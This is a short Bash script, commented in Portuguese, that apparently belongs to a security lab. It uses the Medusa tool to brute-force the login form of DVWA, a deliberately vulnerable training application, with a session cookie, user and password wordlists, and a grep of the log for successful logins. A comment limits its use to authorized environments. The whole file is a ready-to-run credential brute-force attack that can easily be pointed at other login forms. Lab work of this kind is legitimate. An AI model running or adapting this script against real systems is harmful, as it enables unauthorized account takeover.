#!/usr/bin/env bash
#
# ataque_dvwa.sh - Força bruta em formulário web do DVWA com Medusa (módulo web-form).
# USO EXCLUSIVO EM AMBIENTE AUTORIZADO / CONTROLADO.
#
# Pré-requisitos:
#   1) DVWA com "Security Level" = low
#   2) Capturar o cookie PHPSESSID (DevTools -> Application -> Cookies)
#
# Uso: ./ataque_dvwa.sh <IP_ALVO> <PHPSESSID>
set -euo pipefail

ALVO="${1:-10.0.0.20}"
COOKIE="${2:-}"
BASE="$(cd "$(dirname "$0")/.." && pwd)"
mkdir -p "$BASE/logs"

if [[ -z "$COOKIE" ]]; then
    echo "ERRO: informe o PHPSESSID. Uso: ./ataque_dvwa.sh <IP> <PHPSESSID>" >&2
    exit 1
fi

echo "[*] Iniciando força bruta no formulário DVWA ($ALVO)..."
medusa -h "$ALVO" \
       -U "$BASE/wordlists/users.txt" \
       -P "$BASE/wordlists/passwords.txt" \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
       -m FORM-DATA:"GET?username=^USER^&password=^PASS^&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect" \
       -m HEADER:"Cookie: PHPSESSID=${COOKIE}; security=low" \
       -t 2 \
       -O "$BASE/logs/dvwa_resultado.log"

echo "[+] Concluído. Procure por [SUCCESS] em logs/dvwa_resultado.log"
grep -i "SUCCESS" "$BASE/logs/dvwa_resultado.log" || echo "    Nenhuma credencial válida encontrada."
